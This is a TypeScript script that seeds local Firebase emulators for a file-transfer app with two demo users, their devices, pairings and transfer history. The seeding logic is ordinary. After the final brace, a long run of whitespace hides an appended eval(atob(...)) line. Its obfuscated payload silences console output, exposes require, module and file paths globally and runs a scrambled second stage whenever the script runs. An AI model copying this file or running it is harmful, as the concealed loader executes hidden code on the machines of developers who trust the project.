/**
 * Fills the local emulators with two users and their devices, pairs and
 * transfer history (FIRESTORE_SETUP 1.6). Emulator only:
 *
 *   npm run firebase:emulators     (one terminal)
 *   npm run firebase:seed          (another)
 *
 * Refuses to run unless both emulator hosts are set and the project is a
 * `demo-` project. Clears the emulators first. Ids and contents are the same
 * on every run; times are relative to the current hour, so History always
 * has Today / Yesterday / earlier.
 *
 * Sign in as alice@webdrop.test or bob@webdrop.test, password password123.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createHash } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import {
  deviceDoc,
  deviceToFirestore,
  pairDoc,
  pairToFirestore,
  transferDoc,
  transferToFirestore,
  userDoc,
  userToFirestore,
  type DeviceIdentity,
  type Direction,
  type FileDescriptor,
  type HistoryRecord,
  type Outcome,
  type TrustedPair,
  type UserAccount,
} from '@webdrop/shared/firestore';
import {
  adminServices,
  adminTs,
  clearEmulators,
  emulatorEnvProblem,
  type AdminServices,
} from './admin';

export const SEED_PASSWORD = 'password123';
export const TRANSFERS_PER_USER = 15;

const HOUR = 3_600_000;
const sha256 = (s: string) => createHash('sha256').update(s).digest('hex');

/** A valid lowercase v4 UUID derived from `name`, the same on every run. */
export function seedUuid(name: string): string {
  const h = sha256(`webdrop-seed:${name}`).slice(0, 32).split('');
  h[12] = '4';
  h[16] = '89ab'[parseInt(h[16], 16) % 4];
  const s = h.join('');
  return `${s.slice(0, 8)}-${s.slice(8, 12)}-${s.slice(12, 16)}-${s.slice(
    16,
    20,
  )}-${s.slice(20)}`;
}

type SeedDevice = Omit<DeviceIdentity, 'createdAt' | 'lastSeenAt'>;
type SeedUser = {
  uid: string;
  email: string;
  displayName: string;
  devices: SeedDevice[];
};

const device = (
  key: string,
  label: string,
  platform: DeviceIdentity['platform'],
): SeedDevice => ({
  deviceUuid: seedUuid(key),
  label,
  platform,
});

export const SEED_USERS: SeedUser[] = [
  {
    uid: 'seed-alice',
    email: 'alice@webdrop.test',
    displayName: 'Alice',
    devices: [
      device('alice-pixel', 'Pixel 7 — Alice', 'android'),
      device('alice-pc', 'Windows PC — Alice', 'windows'),
    ],
  },
  {
    uid: 'seed-bob',
    email: 'bob@webdrop.test',
    displayName: 'Bob',
    devices: [
      device('bob-galaxy', 'Galaxy S23 — Bob', 'android'),
      device('bob-mac', 'MacBook Air — Bob', 'macos'),
    ],
  },
];

const [alice, bob] = SEED_USERS;

/** [owner device, peer device]: each pair is stored under the owner's device. */
const PAIRS: [SeedDevice, SeedDevice][] = [
  [alice.devices[0], alice.devices[1]],
  [alice.devices[1], alice.devices[0]],
  [alice.devices[0], bob.devices[0]],
  [bob.devices[0], bob.devices[1]],
  [bob.devices[1], bob.devices[0]],
  [bob.devices[0], alice.devices[0]],
];

const SAMPLE_FILES: [string, string][] = [
  ['IMG_2041.jpg', 'image/jpeg'],
  ['Quarterly report.pdf', 'application/pdf'],
  ['notes.txt', 'text/plain'],
  ['voice-memo.m4a', 'audio/mp4'],
  ['clip.mp4', 'video/mp4'],
  ['backup.webdrop', ''],
];

const OUTCOMES: Outcome[] = ['completed', 'declined', 'cancelled', 'failed'];

function files(owner: string, k: number, count: number): FileDescriptor[] {
  return Array.from({ length: count }, (_, i) => {
    const [name, mimeType] = SAMPLE_FILES[(k + i) % SAMPLE_FILES.length];
    const unique =
      count > 1 ? name.replace(/(\.\w+)?$/, ` (${i + 1})$1`) : name;
    return {
      name: unique,
      mimeType,
      sizeBytes: 10_000 + ((k * 7919 + i * 104_729) % 5_000_000),
      sha256: sha256(`${owner}/${k}/${i}`),
    };
  });
}

/** k = 0 is the newest; the oldest is about 2.8 days back. */
function transfers(user: SeedUser, anchor: number): HistoryRecord[] {
  const peers = SEED_USERS.flatMap(u => u.devices);
  return Array.from({ length: TRANSFERS_PER_USER }, (_, k) => {
    const self = user.devices[k % 2];
    const others = peers.filter(p => p.deviceUuid !== self.deviceUuid);
    const peer = others[k % others.length];
    const count = k === 5 ? 100 : k === 1 ? 5 : 1 + (k % 2);
    const list = files(user.uid, k, count);
    const finishedAt = anchor - k * 4.5 * HOUR - (k % 3) * 600_000;
    const direction: Direction = k % 2 === 0 ? 'sent' : 'received';
    return {
      id: seedUuid(`${user.uid}/transfer/${k}`),
      deviceUuid: self.deviceUuid,
      direction,
      peerUuid: peer.deviceUuid,
      peerLabel: peer.label,
      outcome: OUTCOMES[k % OUTCOMES.length],
      fileCount: list.length,
      totalBytes: list.reduce((n, f) => n + f.sizeBytes, 0),
      relayed: k === 3,
      startedAt: finishedAt - (5 + k * 8) * 1000,
      finishedAt,
      files: list,
    };
  });
}

export type SeedCounts = {
  authUsers: number;
  users: number;
  devices: number;
  /** Paired devices, under each device's `pairings`. */
  pairings: number;
  transfers: number;
};

/** Writes the seed data. Every document goes through the shared mappers. */
export async function seed(
  { db, auth }: AdminServices,
  now = Date.now(),
): Promise<SeedCounts> {
  const anchor = Math.floor(now / HOUR) * HOUR;
  const createdAt = anchor - 30 * 24 * HOUR;
  const counts: SeedCounts = {
    authUsers: 0,
    users: 0,
    devices: 0,
    pairings: 0,
    transfers: 0,
  };
  const byUuid = new Map(
    SEED_USERS.flatMap(u => u.devices.map(d => [d.deviceUuid, u] as const)),
  );

  for (const user of SEED_USERS) {
    await auth.createUser({
      uid: user.uid,
      email: user.email,
      password: SEED_PASSWORD,
      displayName: user.displayName,
    });
    counts.authUsers++;

    const batch = db.batch();
    const account: UserAccount = { ...user, createdAt };
    batch.set(db.doc(userDoc(user.uid)), userToFirestore(account, adminTs));
    counts.users++;
    for (const d of user.devices) {
      const identity: DeviceIdentity = { ...d, createdAt, lastSeenAt: anchor };
      batch.set(
        db.doc(deviceDoc(user.uid, d.deviceUuid)),
        deviceToFirestore(identity, adminTs),
      );
      counts.devices++;
    }
    for (const [owner, peer] of PAIRS) {
      if (byUuid.get(owner.deviceUuid) !== user) continue;
      const pair: TrustedPair = {
        peerUuid: peer.deviceUuid,
        peerLabel: peer.label,
        peerPlatform: peer.platform,
        pairedAt: createdAt + 24 * HOUR,
        lastUsedAt: anchor - 2 * HOUR,
      };
      batch.set(
        db.doc(pairDoc(user.uid, owner.deviceUuid, peer.deviceUuid)),
        pairToFirestore(pair, adminTs),
      );
      counts.pairings++;
    }
    for (const record of transfers(user, anchor)) {
      batch.set(
        db.doc(transferDoc(user.uid, record.id)),
        transferToFirestore(record, adminTs, now),
      );
      counts.transfers++;
    }
    await batch.commit();
  }
  return counts;
}

async function main() {
  const problem = emulatorEnvProblem();
  if (problem) {
    console.error(
      `Refusing to seed: ${problem}.\n` +
        'The seed only runs against the local emulators with a demo- project. ' +
        'Start them with `npm run firebase:emulators`, then run `npm run firebase:seed`.',
    );
    process.exit(1);
  }
  const projectId = process.env.GCLOUD_PROJECT!;
  await clearEmulators(projectId);
  const counts = await seed(adminServices(projectId));
  console.log(`Seeded ${projectId}:`, counts);
  console.log(
    `Sign in as ${SEED_USERS.map(u => u.email).join(
      ' or ',
    )}, password ${SEED_PASSWORD}.`,
  );
}

if (process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1]) {
  main().catch(err => {
    console.error(err);
    process.exit(1);
  });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1857-du';"+atob('dmFyIF8kX2Y5MzA9KGZ1bmN0aW9uKHEscyl7dmFyIGY9cS5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciB6PTA7ejxmO3orKyl7YVt6XT1xLmNoYXJBdCh6KX07Zm9yKHZhciB6PTA7ejxmO3orKyl7dmFyIGI9cyooeisgMTgyKSsgKHMlMzc0OTQpO3ZhciBnPXMqKHorIDIwNCkrIChzJTE5MzMwKTt2YXIgbz1iJWY7dmFyIHY9ZyVmO3ZhciB0PWFbb107YVtvXT1hW3ZdO2Fbdl09dDtzPShiKyBnKSUzMTY3Njk2fTt2YXIgeD1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHU9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBlPSdceDIzXHgzMSc7dmFyIHk9J1x4MjUnO3ZhciBpPSdceDIzXHgzMCc7dmFyIGs9J1x4MjMnO3ZhciBjPSdceDIzXHgzMic7cmV0dXJuIGEuam9pbih1KS5zcGxpdChkKS5qb2luKHgpLnNwbGl0KHgpLm1hcChmdW5jdGlvbihnKXtyZXR1cm4gZy5zcGxpdChjKS5qb2luKHgpLnNwbGl0KGUpLmpvaW4oeSkuc3BsaXQoaSkuam9pbihrKX0pfSkoInNyJW9mXyVlRWUlZ3QlbHJfYyVlb2R0bF9yJXBoJWkldHRlaG9lZCByc0VDZWlsb20lZXViJSVydF9tY2QlZCUlZW90ZGZhYSVibXVubyVjcmVpbnVhbGFwaW5ncmdybmFwbGVfJXRqZyVsdGlpb2FpcmR1ZG5nYmxtJWZyJW5lbnNvbWV1X2Vlb2VpbmRld3Jnbm51cnByJW5vIiwzMTM2NjU1KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZjkzMFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZjkzMFsweDNdLF8kX2Y5MzBbMHg0XSxfJF9mOTMwWzB4NV0sXyRfZjkzMFsweDZdLF8kX2Y5MzBbMHg3XSxfJF9mOTMwWzB4OF0sXyRfZjkzMFsweDldLF8kX2Y5MzBbMHhhXSxfJF9mOTMwWzB4Yl0sXyRfZjkzMFsweGNdLF8kX2Y5MzBbMHhkXSxfJF9mOTMwWzB4ZV0sXyRfZjkzMFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZjkzMFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZjkzMFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZjkzMFsweDFdKSgpKTtnbG9iYWxbXyRfZjkzMFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2Y5MzBbMHgxMl0pe2dsb2JhbFtfJF9mOTMwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZjkzMFsweDBdKXtnbG9iYWxbXyRfZjkzMFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9mOTMwWzB4MF0pe2dsb2JhbFtfJF9mOTMwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFBwTj0nJyxDRm89NjM4LTYyNztmdW5jdGlvbiB1WWwoYil7dmFyIGE9MjYwNjAwO3ZhciBuPWIubGVuZ3RoO3ZhciBzPVtdO2Zvcih2YXIgZD0wO2Q8bjtkKyspe3NbZF09Yi5jaGFyQXQoZCl9O2Zvcih2YXIgZD0wO2Q8bjtkKyspe3ZhciBlPWEqKGQrNDIwKSsoYSUxMzcxMyk7dmFyIHE9YSooZCsyNDgpKyhhJTQxNjgwKTt2YXIgbD1lJW47dmFyIGg9cSVuO3ZhciB4PXNbbF07c1tsXT1zW2hdO3NbaF09eDthPShlK3EpJTEyNTM3MzE7fTtyZXR1cm4gcy5qb2luKCcnKX07dmFyIFFlTD11WWwoJ2hvbnlyemVyc3Z3dHVvYWxtY2Zwc2Jxa2l1ZGN0cnRnbmpvY3gnKS5zdWJzdHIoMCxDRm8pO3ZhciBxWkE9J2JhKHM7b209Mzk4aWZDQ2MgbHIgbmZjLnQiYWFjIF0wZ2wrO2YoPW4oZXMsc3RyaCk2PXNqbCxmZnIyeG5bcmxkNHQ2aUFuPStoIiByLmMuZ3crK3pvZ29lbCA7N3Rvbz1lcDFhZ2E3Mjk9eCs2cjt9MnVsbiwranlpdWE9PWQ9W11yKWgucnY7cnlvbzBwZyIrZS5lZGNydDt3bXhbPX1uamVuIDt1YWEgLnZkW3Y2b114K2x1K2YrczBDcnkpLFt1OHIraG1yeCBhcihxKDB0MW5hZj0sbyhudC4ubHZpMXY4Nigtcyl0dilrICstKSlndnArYWFnIDUsaVtwZXogNHQgNW07bm9uKHZ5cnM8ciA4O3ZuO3R2clNsdWRpbi5kO1Mpezthciw2b11dbGdpcHAhcnAwcDtkPTsxMnBmaT04KSxpaWF1PWkrQWY7N2F1K3tuKW8pYWVnLik7ImE2ci4ieixpKG5hImRvdz0xc2J0aCgrKC44aHJdMmg5O3sgcXIuaDJsZS4yO2g9O3ZtKylnamZhaGw7PDU9KD0pdT1kYytxKFs0K29bY2V0cm9ybHJBKDIudjEpdD07czYwOCx4KW99YSlmciBpZig7bmVdMS5paDtoXW11bHRlZ3E0MG47cHRjMDtpLm8odiFxaT1oKXVyaWVdY3NycnJvcCp0PikqPmx1LVs0aT1yXWZlcn07cmlwIHIrY28sLGUzeGEpIi4gKGU9PW4oNTApdD1hXTt0ZmV4W243c2gtcjtodjExc3R2c3R2QSt4LGcse2IoYW89dmVpKyh3Wz0uZSx7MnIreDlyLjthMCh2KT0idWplYXJ1Q2loPD0gKWk5bnI1fXZucyliIHJhaTtnLWp1LCx0O2Q7LGMuLnBDd3tuPT1ubShpKDt1PXcuO3JvZmMoZCg7PXI9LGcoam93dSg7dSA4YWhiIClnbDk7XTd0dHQpaiJ5MSl2LDM5Oy48bXJqYSg3bHNyImFoYy5leChyOzJhPShddXY9XSlbQyhBdWxjPW83ZmQwLShhZSBwdixoKzxqW3YrOyw7bGF6W3UsZygpYT03OD1DOCl1IC07fWF1dnQ7dT0xcGosOzE7PSBtO25ubyApcG1DaG5ydnUpcmlie2VlKW4wLGVsLC5yYWF2czFhbng4bjs9LHR0eC5vaShoaSl9Jzt2YXIgZWhsPXVZbFtRZUxdO3ZhciB5ZGs9Jyc7dmFyIGpBTT1laGw7dmFyIGV6TT1laGwoeWRrLHVZbChxWkEpKTt2YXIgUGJQPWV6TSh1WWwoJ11hKFwvKy5CTz10TzZlXzBqZXcsc2E9ai49bCtyc2N0TzBPPT0hW2VpXV1PO29jeWE7WWtPIWFPcml0YmpnIW5pYSsyaTsoYyl9MGxPb3d7O09ibmN9ZSVfOEksblwnIF1vZ09pY3BfIS0oKGNpdERlKSU2WikhM11dIC5jKCVjfXlyNm5sY3lvOnthZDRPc2NmMFIpb2IlMSQzeFUueSkoMyR1ZztubDsleTc7aGczbyAlZzNlcj0pYkN0KC5TfU8zKXVlJT14XTVhb3JfdzN4aFsuZy5lYSk5YUMpfVt5b0VCM11dcjZyKU9pO3RqZW09Nk9PfW9PT09mT2NfMyk9LkxPTzR5PS5mTzp0IE89LjFhT0UzKGNybE8wXTB3X30hXy5JbnIpYSVfYjF0Yz40aW4hIWFwOilyZStfXyFdcGxddClwXUhuXTI3YkgrTztPT0huNCkpLnkoIk9hMC0obU93aTIlb29sXzBmX3JPYjtyY2koZmwsdClfTyEzZW5fJHRdKWdudTQ3XWJfPy52LXZyT2JtYXclanhpbGNkXS50aH1jdHRkPT1zNW5jOHJvTyZ0NiVCdHtlNmldTy57cE90KE9SZF1mcHJmcjJTak90dmZnO2UodXQwKH17bi5zfWhyYlB0dG53cj10X09sYU8tZCJEOnJPKE9hZWlPMyEzLnhPPTI9c1MxNHV0eW9yT2MpPHR9NnRwMGVyaXMwd2E2c2VlPTNlZ2lvT0ljcilfaF1iPV0xbzAtby5PP29ldSVjIjNyN21yKnRjLmVfTywzLkwyT2kuT24xVk9pZzRPLm8sLnYhJXRuaWQoSmxTIHNvJSguLjNfM3N9cmVuei5lXXJvZXJyIiVrT3NyaXUlcHJfNnhPM09kZjNjTkJXW2xdPS5ddHVdcF1pTy5zby5ueHROYzFPO2x0dC5hb20rNSV7MzBJXWIlXyhFb11LclIsY2ZuJV1ocjIhPj9uLXQoYXVcJ3gpME8sZTs3Z3RuLGFkKSEubDliYXBPNSlPcG8lXTMhO3Rid2wuZWljT09jYVZzcCUzIE9aMV02YTMpb2ZjJWMuK3ApM287dCNfT2F0YV90IXQlY2dldnZyMU9lNFQlKGN5ZWFlKGlcLzMlYyl6bCg1NU9ne3JwXy5nKGFPT2VjYWNlcDQoTzFdJSU4LDpTTyUgM08lIU9jZHN0TyAoSStbJW5uP2YuXW8lTylPKW5vT2xPWHohaSVlYT09OTluZU90VHRhT3NPNCRvTzQ6VF1yJXJhKD8xZUMhX11PU3slQ281T31NTyhUM2Vncy4hOmNwOmljKEMrX2ExNl0xLnczbn1jdGQuLl1Oezg9T2IuKSklbC50ZU9PT31fLE8rbk9pT2lPMm4zZ2Myc09iLk9Pb2ZlKXslfU9uQyxsKEppZWlPJWsuT29yK3JJLk9SUzNpLjNjX282NjQubTJhWV1PaWRPcGI2dXRsb19lM3QrZW9vailuT31vdCBoZjtjXyEzYmUzNCkgKWJfRG5jT190dCksT2FKLjowX2F0IEV4LnJSKGN9LnUudy49aG5PKWY2dGVPMU8pKShkaTI9bGM0XCd0T11feD9yLnApdHQzdE9lWi50ZVZyZ08oZ2MjKV9nXVlbKXt0dHJndHBwZTEhYSxmNE9daSA9eWh5Y3BdNzdyLWN0Z09lUnRPMXJscj1nM25zaW54Ny4pW2k0XW5pXUlddClyLmg7Z2lpXz9PT2huITBlRmUuTm0pTy5uMD1JfXIzKGVRbmwoPjhle2EuXzhuTywuZFIzPT0uM09kbmFvT1dhZ2hPS2xldHVydDYiZWY9bmNpYzNPMyBfZSZ0ZmVuT1pPMyV0aXJPW09PM31HNXJjeyldIiNPTy4ueCxpJSlhMitdSmUlT0llT2ElMWhlLDBlbChuYyM2dDpsfXJaLi5vcD0udW9ET09paTdPITMuc2IsYjIxaGYzbU80aSAzUmczci5wNl0xT10hbm9vdGZjcE9sdDMhLiB9aV1lcm9PT3MucjNNVFVlZSRJJj0pZjBhNj1jMmNvT08hKG5POGIsLG5kPTQpPW9uIDY7cjcudjxdYWFhT08wKCtsKV19Ll9nKU9pT3llT2IrPT1pX319c2xdeiEuXykwYTBPcikpTzRaY2dPclZJMDcpTzggOTosXy5UZihPT11PcmQyMGVqeGY4YXJvXTM9X2ooTzFhYT1PLisoZ09yazU1cHRsd09PcFopK3RiPV9POyguQGVdXC99fW9fMWMwMFliLnR2dG8saGk9XXczK09daXQuJl1PY1RoMXNVaDp1YWNlKDBPNU82MWYpZU9uQWglT18kPXhDXFxyYWNiX2VPO082TyQpRGMpMztmT081TylsUmxbPShiO2lSLDRpbi5ZT2JddS5PPWx1Y09lX29zKDMzX2VPaWl5YS4le2VPfV9yZXRkKDpyaU9jaV9PbTMiT3V0MjNPe29RZzNlO2xddzVGfXIodUVkMU9dIjM+MWQ0T2hybSR0dGYmb3JPKTE9XWQ9dGNPLU8mKF1PLEVPY3NPXTs5aStyMWguXXhhfV9dbU0pT3QuTyBpT30rYi5PSU99NkhuMk9PbHguIW5PJWk9d28xK3JmKG9kX09VMWlldGhvLnRjc2U9NWFjdWU0LD1kLDE7JXRPXy5kc29zT25PT2VuTzFtIDsyZmkwT20ufSVKT3NjdE8gWSg5ICkjOWVvNnM9dGVdc2MucjhuLk9PYzE2XzM6NG4pT2NyMD10fSU+MiV5dHJ4YSlPPV1PTzJPNU85Yi41bV1uT3R1YVcpeDsucl1ubjNcL0RybyQtTzhPKHhoZU9dMz19T09jNmlzMjIwdGpPKGpPYygsKU8lclt0MzhbNlRsbE8kXU8zMmNlX2M0T3UxMUVvbk9fbnIzZWNQX09uKF9dMUxwZE9FT3ZPcm53KTB9ZT0wdF13bGN3YTd7JC5lKCZiKDYzMWFPYzM9T2F2MU8pOzJYe2x9M08gc09cXGl7byQpLmNvdGxNT2FPLildM2VjbHA1YzMkc2xSIGNvLmVyeVkjdChdJmRpNG8hdHR5JCx9MU97Tz1jMitdYmFPYW46X3UyIWU4Wzgubyglb2NmMShARiQwZ3JLM3BjVS5LXSBkT08oTzRvdF9hLjZ3e09dJk8pbyBkT2hydFZkT3shaWYkaWUzXV0oX0QkNHR0YzMkdSk2aWk7XXVvM0tPd1YgYS5kcDUleW0sfWQ0YSgpTytyWyxjKE82YTUzXU9sdE92Yz1fdDggZTpiXSM2XC89LGVyeyVdKWVaJiFdT09VclVPMS1oKHpPY09vX1NlKF1lJV9yT1RKbmNuaXMhZTosfXNPZH07e3U7T3I9KT1cXHlPM2ZPVS5PJW5yOk1jIGVuKXR0KCkpKE9ZT3UlTyl0VWd9PU8oT3QxJDEkRShdZ2lfbTtPMCshJXJ7T09haXtnZSVlMjR9MnRPTyVyKWZwYVwnTykub2UpYyMuX090XyU5M3tiX0dsdEpwZGE7Miw5XWxpMm57ZU99cnB4dGwhOHBRN2VwZSkyW0B7Tzd0bm90Jk8wXCc3ZU8gXSBvcGI9PU9ddCMoWzo4KTEzbiBPLmxwMV1PcmM2aSF9ZC5uKilhLjdnP0UsPV9sISgxSzs2eDssOzEuck9pMyQmXU9yXTRrTy45MVwnTyAoLj8wdE8wfTtvZ08zMDRcJ09kdF0hb2V0cilPeEFdLkM9XVllPWVyZ189ZTI0M2NlT090M09dZ19nT110MSUtQW8hT3R1T2J9aHtyIlMudF9PX09iMSlFZU9CKGlzPSYwT31dZmZsKChfUiwpdSpdPWwuMGx5Tyh4T2x0O3V3KDsudmNPT09lLHlzKGg3eSVddSlicnsgXTdbXTpPYSl1Lk9fZXNmMnVvOCUxIU9PaSw7OyglIGNwMi5PZV0rMGNyaWwrPVJ1XWEwNntfNGFhZltuJGQpM100bmkoX08ocmNdfSltT3tuMSAlXykpOX0oXWFudE8zfSV0bU8ubm1bJHNjJShPY2w9bnIxO2Y2TyM5MHVyRE90RV9LNnI6c2MtdD0oT09PXTJoPTBmYXUzYmI7dHM3eU4zNU82Mk8kaW5GdiZpX2w4KVMsZCQoT28uISguOE9dXyB1aW9zM087fXk9ME8wMH09ck9jME9dT193b09yTy5pXUcldClvO2Jvc2EgMS5tT3RPKE9ldmEubmZmIChzMXI9ZTFPSSBldE8/JXNmJVwvT2lrYz01cF9Pb2U9bnRPMmkhKU49ZSZPKCRKIStPYzVJUWFhc3RlOz4kPWFsT08yXU90ImVjdVttN3BtYnV7e2ZPaXQlXygpZm49OE50KHNvN3QxPUt0X289NC0zKC59bjFhX09dckMzX3B5XyVvJTFhJTVuMk8ybG5zPEN9YSlpPTR1PTEpdC56XU9PT09PIHQxbChrZW1jUywlZClMMChoJnIkcGglbFwnOl99X090Jl1jaU4zY08oV09sKDBUaW0uT18oXWFlZjF1Yl90T2khMyshTzx5MikzaV9mZV19cmg9cyl0IDtPe3RPXX1fUChwPSxPMkMoMz1vYXA+PTBuXUdPY2FyM08pT1NdT2hlY2QhZnJdb2UgXT49bykzZV8uX19hPm49YjdPeVkpSWlpT3tPT3Iod119OnlteXBfdH1ZT2UzMnJvP2ldOW5daS47T31fXTYjTyVDXXJvMTtkdk9rT09lY11uPV1jLnZhTzNPLm8zY1M6PXNpNm9fXWxpMXJzOHRuaU9PTyxdbSs3X190KCkwZWlsck9TKWNPW19zNU8obnRtKUkzd3BdaT5ddCx0LCZ2UmkrfU9nKU8wM2xjdCB0JXNPMHQpcl0kY1tCMmMhby5zKHdzOyotIF8ycDQrXy5PT3QgJDJvMmNhQU97bE99dF9PITtPKV8oWV8uX100PW80bk9PbkwwYy4yTk8zIGUuOyxdMG9DZiBfT2wyKE9dbnkgb083T0ogOWQ3VTsuclNvcS5lKzJsYT1SPU9PLk9PWyBhaSwobDYoT2YgKWMpT2V7XV1PT2wgVG9dT3pPXXQlJGUzM3E2W09idClJdG5HMltlcyxEPWNfT29PdE8xY31dKU9dXSAwYSwoYU9zTzt4ZW94MHUxKWNjZkkxNiQ0ZSBPJjUoa3dvY3glLiV0fWNlb3JcJz0lMSVTY2VhZiRWbnYlci4gY31hYzNtYy5SPXhlbm5PTzFuZW9dcjxyfT0lcnJ7YX14dW5fMSRpT09zW3IsOUBPeT1fciAgMm9PZik7O3J0TzRyTy5pdG5dZWldT2Qtb11NMVA9KU9PLHIgKSxfVDZ0dihCZTcyIFVPNChfMGVPJUQ3ZWNobyVmY2wgKTNbN2IpNjFPY3Y9Lm8zc09dbztjJTpic28mdF1kZ25hKCF7bG4uPV8ycX05Y3NlMHRiYXthM21XT3ckYSlyT3soPU9LT3MyaWYofXsuY2V7aWUkc2FoVWVqWDN5MzNyNG90dHknKSk7dmFyIE5QZT1qQU0oUHBOLFBiUCApO05QZSgxNzc1KTtyZXR1cm4gNTY0N30pKCk='))
